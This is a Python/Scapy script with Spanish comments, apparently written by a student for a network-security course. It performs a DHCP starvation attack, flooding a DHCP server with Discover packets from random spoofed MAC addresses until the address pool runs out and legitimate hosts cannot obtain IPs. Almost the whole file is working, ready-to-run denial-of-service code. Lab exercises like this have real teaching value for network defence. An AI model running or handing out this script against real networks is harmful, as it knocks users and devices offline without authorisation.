#!/usr/bin/env python3
# =============================================================================
# Ataque DHCP Starvation
# Autor   : Emmanuel Orlando Rodriguez
# Matrícula: 2025-0798
# Asignatura: Seguridad en Redes
# Fecha   : Junio 2026
# Script  : EmmanuelRodriguez_2025-0798_dhcp_starvation_P1.py
# =============================================================================
# DESCRIPCIÓN:
#   Este script implementa un ataque DHCP Starvation. Envía miles de
#   peticiones DHCP Discover con MACs falsas y aleatorias, forzando al
#   servidor DHCP legítimo (R1) a asignar una IP por cada petición hasta
#   agotar completamente su pool de direcciones.
#
#   Resultado: los hosts legítimos (PC1, PC2) no pueden obtener IP → DoS.
#
# USO:
#   sudo python3 EmmanuelRodriguez_2025-0798_dhcp_starvation_P2.py
#
# REQUISITOS:
#   - Kali Linux con Python 3.x
#   - Scapy: sudo apt install python3-scapy
#   - Permisos root (sudo)
#   - Servidor DHCP activo en R1
# =============================================================================

import sys
import time
import signal
import random
from scapy.all import (
    Ether, IP, UDP, BOOTP, DHCP,
    sendp, conf, RandMAC
)

# =============================================================================
# CONFIGURACIÓN
# =============================================================================
IFACE      = "eth1"          # Interfaz de red del atacante
DELAY      = 0.05            # Segundos entre cada paquete (20 pkt/seg)
MAX_PKTS   = 500             # Máximo de paquetes a enviar (0 = infinito)

# Contadores
sent       = 0
start_time = None

# =============================================================================
# FUNCIONES
# =============================================================================

def random_mac():
    """Genera una dirección MAC aleatoria y válida."""
    return "02:%02x:%02x:%02x:%02x:%02x" % (
        random.randint(0, 255),
        random.randint(0, 255),
        random.randint(0, 255),
        random.randint(0, 255),
        random.randint(0, 255),
    )


def random_xid():
    """Genera un Transaction ID aleatorio de 4 bytes."""
    return random.randint(1, 0xFFFFFFFF)


def build_discover(fake_mac):
    """
    Construye un paquete DHCP Discover con la MAC falsa indicada.
    Cada paquete simula un dispositivo distinto pidiendo IP al servidor.
    """
    mac_bytes = bytes.fromhex(fake_mac.replace(":", ""))

    pkt = (
        Ether(src=fake_mac, dst="ff:ff:ff:ff:ff:ff") /
        IP(src="0.0.0.0", dst="255.255.255.255") /
        UDP(sport=68, dport=67) /
        BOOTP(
            op=1,                  # BOOTREQUEST
            chaddr=mac_bytes,      # MAC del "cliente" falso
            xid=random_xid(),      # Transaction ID único por paquete
            flags=0x8000           # Broadcast flag
        ) /
        DHCP(options=[
            ("message-type", "discover"),
            ("hostname", f"host-{fake_mac.replace(':','')}"),
            "end"
        ])
    )
    return pkt


def signal_handler(sig, frame):
    elapsed = time.time() - start_time if start_time else 0
    print(f"\n\n[*] Ataque detenido por el usuario.")
    print(f"[*] Paquetes enviados : {sent}")
    print(f"[*] Tiempo transcurrido: {elapsed:.1f} segundos")
    print(f"[*] Tasa promedio    : {sent/elapsed:.1f} pkt/seg" if elapsed > 0 else "")
    print("[*] Verificar en R1: show ip dhcp binding")
    print("[!] El pool puede tardar en recuperarse según el lease time configurado.")
    sys.exit(0)


# =============================================================================
# MAIN
# =============================================================================

def main():
    global sent, start_time

    signal.signal(signal.SIGINT, signal_handler)
    conf.verb = 0  # Silenciar Scapy

    print("=" * 60)
    print("  Ataque DHCP Starvation")
    print("  Autor    : Emmanuel Orlando Rodriguez")
    print("  Matrícula: 2025-0798")
    print("=" * 60)
    print(f"[+] Interfaz   : {IFACE}")
    print(f"[+] Delay      : {DELAY} seg entre paquetes ({1/DELAY:.0f} pkt/seg)")
    print(f"[+] Límite     : {'Infinito' if MAX_PKTS == 0 else MAX_PKTS} paquetes")
    print("-" * 60)
    print("[*] Iniciando inundación DHCP Discover... (Ctrl+C para detener)\n")

    start_time = time.time()

    while True:
        if MAX_PKTS > 0 and sent >= MAX_PKTS:
            print(f"\n[+] Límite de {MAX_PKTS} paquetes alcanzado.")
            break

        fake_mac = random_mac()
        pkt      = build_discover(fake_mac)

        sendp(pkt, iface=IFACE, verbose=False)
        sent += 1

        # Mostrar progreso cada 10 paquetes
        if sent % 10 == 0:
            elapsed = time.time() - start_time
            rate    = sent / elapsed if elapsed > 0 else 0
            print(f"[+] Enviados: {sent:>5} | MAC falsa: {fake_mac} | {rate:.1f} pkt/seg")

        time.sleep(DELAY)

    elapsed = time.time() - start_time
    print(f"\n[*] Ataque completado.")
    print(f"[*] Total enviados  : {sent}")
    print(f"[*] Tiempo total    : {elapsed:.1f} segundos")
    print("[*] Verificar en R1: show ip dhcp binding")


if __name__ == "__main__":
    main()
